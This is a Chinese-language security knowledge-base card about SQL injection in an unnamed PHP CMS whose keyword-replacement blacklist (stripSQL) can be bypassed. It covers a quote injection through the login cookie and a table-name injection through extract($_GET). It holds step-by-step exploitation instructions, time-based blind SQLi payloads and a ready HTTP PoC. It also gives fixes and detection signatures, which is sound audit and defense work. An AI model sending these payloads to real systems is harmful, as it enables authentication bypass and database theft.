---
id: web-generic-sqli-stripsql-nbsp-blacklist-cookie-table-injection
title: 源码泄露审计出的 stripSQL 关键字替换黑名单绕过：Cookie 登录参数引号注入 + `$table` 表名拼接注入
type: scenario
domain: web
path: web/generic/sqli
technique: stripsql-keyword-replacement-blacklist-cookie-table-sqli
tags:
- php
- sqli
- blacklist-bypass
- cookie
- table-name
- source-audit
- time-based
- extract
- stripSQL
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V980
  verified_at: '2026-11-20T23:40:39+08:00'
  notes: 已对照原文全文与8张图片（含局部放大图）核对：common.inc.php 对 POST/GET/COOKIE 均 stripSQL 且 addslashes 仅覆盖 POST/GET、extract($_POST/$_GET)（图01）；stripSQL 的7条关键字替换为 nbsp（图02）；admin.php 从 Cookie 取 username/password 后在第43行单引号拼接（放大图确认 username=$_username 两侧均有单引号，图04）；Cookie 引号注入 payload master%27%20and%20if 与 15,927 millis 延时（图05）；ajax.php mod/op→password.inc.php 的 $sTable/$iID 拼接（图07）与表名注入 5,026 millis（图08）均与原文一致。卡片 PoC 为对截图 payload 的等价简化（原文截图含 user`0WHERE@2018... 等混淆写法，卡片用 user` WHERE 1 AND (SLEEP(5))-- 等价构造，手法不变）。卡内无 sources/URL/文章ID，wiki链接均存在；与 htmlspecialchars/addslashes、fastadmin 表名注入等卡不同入口/过滤器，dedup related 成立。原文未给产品/版本，未设 affected_versions。未验证点：未在真实目标复跑注入。
url: /docs/web/generic/sqli/web-generic-sqli-stripsql-nbsp-blacklist-cookie-table-injection/
draft: false
kb_aliases:
- stripSQL 黑名单绕过
- 关键字替换 &nbsp; 过滤
- Cookie 登录 SQL 注入
- 表名参数 SQL 注入
- extract 覆盖全局变量注入
- 源码泄露审计 SQLi
---

## 一句话结论

某 PHP CMS 的公共入口 `common.inc.php` 对所有外部数组做 `stripSQL()`，但该函数只是把 `union / insert / update / delete / outfile / or / WAITFOR DELAY` 等少量关键字替换为带 `&nbsp;` 的字符串，既不处理引号、`AND`、`IF`、`SLEEP`、`#`、反引号，也对 `$_COOKIE` 不再做 `addslashes`；因此后台登录 `admin.php` 里从 Cookie 取值后直接单引号拼接的 `username` 可注入（`master' and if(...,sleep(5),0)#`），`ajax.php` 经 `extract($_GET)` 得到的全局 `$table` 又被 `password.inc.php` 直接拼进 `FROM` 子句，形成第二处表名注入。

## 原理

- **过滤函数只做关键字替换**：`stripSQL($sString)` 用 `preg_replace` 对数组逐项处理，`$aSearch = ['/union /i','/insert /i','/update /i','/delete /i','/outfile /i','/ or /i','/WAITFOR DELAY/i']`，替换串是在关键字中插入 `&nbsp;`（如 `union&nbsp;`、`&nbsp;or&nbsp;`）。这只影响上述精确写法，`and`、`if()`、`sleep()`、注释符 `#`/`--`、单双引号、反引号都原样保留。
- **Cookie 路径没有 addslashes**：`common.inc.php` 先 `$_POST=$_GET=stripSQL(...)`、`$_COOKIE=stripSQL($_COOKIE)`，随后仅在 `!get_magic_quotes_gpc()` 时对 `$_POST`、`$_GET` 做 `addslashes`（`$_COOKIE` 不在其中）；`extract($_POST/$_GET)` 也不覆盖 Cookie。因此在 Cookie 里放引号不会被转义。
- **登录 SQL 的拼接形态**：`admin.php` 通过 `_getCookie('username')`、`_getCookie('password')` 取值后执行
  `$sSQL = "SELECT * FROM `".DB_PRE."user` WHERE username='".$_username."' AND password='".$_password."'";`
  两个变量都在单引号内直接拼接。Cookie 值经 PHP 自动 URL 解码后进入 SQL，`master' and if(ascii(substr(database(),1,1))>97,sleep(5),0)#` 先闭合引号、注入布尔/时间条件，再用 `#` 注释掉 `' AND password='...`，黑名单对这些 token 均不生效。
- **表名拼接**：`ajax.php` 用 `$mod`/`$op` 决定 `$_module`/`$_operation`，`mod=jacksoft` 时 `require_once(SYSTEM_ROOT.$_module."/ajax/".$_operation.".inc.php")`；`$table` 来自 `common.inc.php` 的 `extract($_GET)`（全局变量）。`jacksoft/ajax/password.inc.php` 中
  `$sTable = $table; ... $sSQL = "SELECT id from ".DB_PRE.$sTable." WHERE id=$iID AND password=$sPassword";`
  表名未加引号/白名单，`table=user` WHERE 1 AND (SLEEP(5))-- ` 即可闭合标识符并注释掉原有 `WHERE`，形成时间盲注。
- **为什么危害成立**：两处都是直接的字符串拼接 SQLi；`password.inc.php` 的 `$sPassword=md5($password)` 使密码本身不可注，但同一条 SQL 的 `$table`/`$iID` 位于拼接上下文，表名处的注入足以控制整条查询；登录注入则可绕过认证或盲注拖库。
- **来源背景**：文章是在 Web 根目录发现 `wwwroot.zip` 源码包后审计得到（源码泄露本身是另一类问题，见关联卡）。

## 触发条件

- 目标使用该 CMS/同构代码，且 `common.inc.php` 被所有入口包含，启用了 stripSQL 这类"关键字替换成 `&nbsp;`"的黑名单作为唯一 SQL 防护。
- `admin.php` 登录逻辑从 Cookie 读取 `username`/`password` 并单引号拼接进 SQL；Cookie 未经 `addslashes`。
- `ajax.php` 可访问，`mod=jacksoft&op=password` 命中 `jacksoft/ajax/password.inc.php`；`$table` 可经 GET 进入全局作用域（`extract`）并拼进 `FROM`。
- 数据库/应用能正常响应错误或时间差异（时间盲注需要可执行 `SLEEP`），或存在回显/报错可用于其它注入方式。

## 利用步骤

1. 源码审计：先看 `common.inc.php` 的 `stripSQL` 黑名单与 `addslashes` 范围，确认 Cookie 不在转义范围、`AND/IF/SLEEP/#/反引号` 未被过滤。
2. 登录注入：向 `admin.php?mod=jacksoft&op=main&do=sign` 发送带 `jacksoft_username`、`jacksoft_password` Cookie 的请求（Cookie 值 URL 编码），如 `master' and if(ascii(substr(database(),1,1))>97,sleep(5),0)#`，比较响应时间确认注入；按布尔/时间逻辑逐位取库名、表名、管理员密码哈希。
3. 表名注入：请求 `ajax.php?mod=jacksoft&op=password&table=user` WHERE 1 AND (SLEEP(5))-- `（` 需 URL 编码为 `%60`），观察 `password.inc.php` 的 `wrong`/响应时间；通过 `SLEEP`、`IF`、子查询继续盲注。
4. 结合登录注入的凭据或表名注入读出的数据接管后台；测试环境勿在生产乱注，注意 `SLEEP` 压力。

## PoC

```http
# 1) Cookie 登录注入（admin.php），username 值需 URL 编码后放入 Cookie
GET /admin.php?mod=jacksoft&op=main&do=sign&from= HTTP/1.1
Host: target
Cookie: jacksoft_userid=1; jacksoft_username=master%27%20and%20if(ascii(substr(database(),1,1))%3E97%2Csleep(5)%2C0)%23; jacksoft_password=x

# 2) 表名注入（ajax.php → jacksoft/ajax/password.inc.php）
GET /ajax.php?mod=jacksoft&op=password&table=user%60%20WHERE%201%20AND%20(SLEEP(5))--%20pxq&password=1 HTTP/1.1
Host: target
Cookie: jacksoft_userid=1
```

说明：原文截图中的具体 payload 含时间盲注条件，正文未给出完整回显/延时数值；未在真实目标复跑。

## 变体与关联

- **过滤绕过变体**：黑名单只替换固定关键字时，改用同义函数/语法（`AND`、`IF()`、`BENCHMARK()`、`SLEEP()`、`/*!...*/`、大小写/注释拆分、`||`/`&&`）通常即可；同类"关键字替换型过滤"绕过见 `[[web-generic-sqli-keyword-double-write-bypass]]`、`[[web-generic-sqli-case-sensitive-blacklist-backslash-blind-ascii]]`。
- **表名注入**：FastAdmin 的 `table` 参数拼接是另一实例（`[[web-generic-sqli-fastadmin-ajax-weigh-table-param-injection]]`）；审计时重点看 `Db::name($table)`、`FROM $table`、`extract($_GET)` 产生的全局变量。
- **Cookie 注入**：登录/记住我功能从 Cookie 取值时，注意 `addslashes` 是否只覆盖 POST/GET；同类见 `[[web-generic-sqli-dotnet-usercookie-json-hashtable-initpwd]]`（不同语言但同为 Cookie 注入）。
- **源码泄露入口**：备份包/源码包遗留 Web 根目录的发现与利用见 `[[pentest-recon-migration-old-site-backup-tarball-source-leak]]`。
- **边界**：若改用参数化查询/白名单表名，或对 Cookie 也做转义/校验，注入失效；MySQL 的 `SLEEP` 可能被禁用或超时限制。

## 检测与防御

- **修复**：所有 SQL 使用参数化查询（PDO/预处理），表名/列名等标识符用白名单枚举；不要用 `extract()` 把请求参数导入全局作用域。
- **输入处理**：Cookie、Header 等非 GET/POST 来源同样要校验/转义；`stripSQL` 这类关键字替换不能作为 SQL 防护，最多是日志特征。
- **源码与部署**：不要把 `wwwroot.zip`、`.tar.gz`、`.git` 等源码/备份放在 Web 根目录；定期扫描静态目录。
- **检测**：请求 Cookie 值出现 `'`、`#`、`--`、`sleep`、`if(`、`substr(` 等组合；URL 的 `table` 参数出现反引号/`WHERE`/注释符；同一会话短时间内大量响应时间异常（约 5s 倍数）的请求；数据库慢查询日志中出现带 `SLEEP` 的语句。
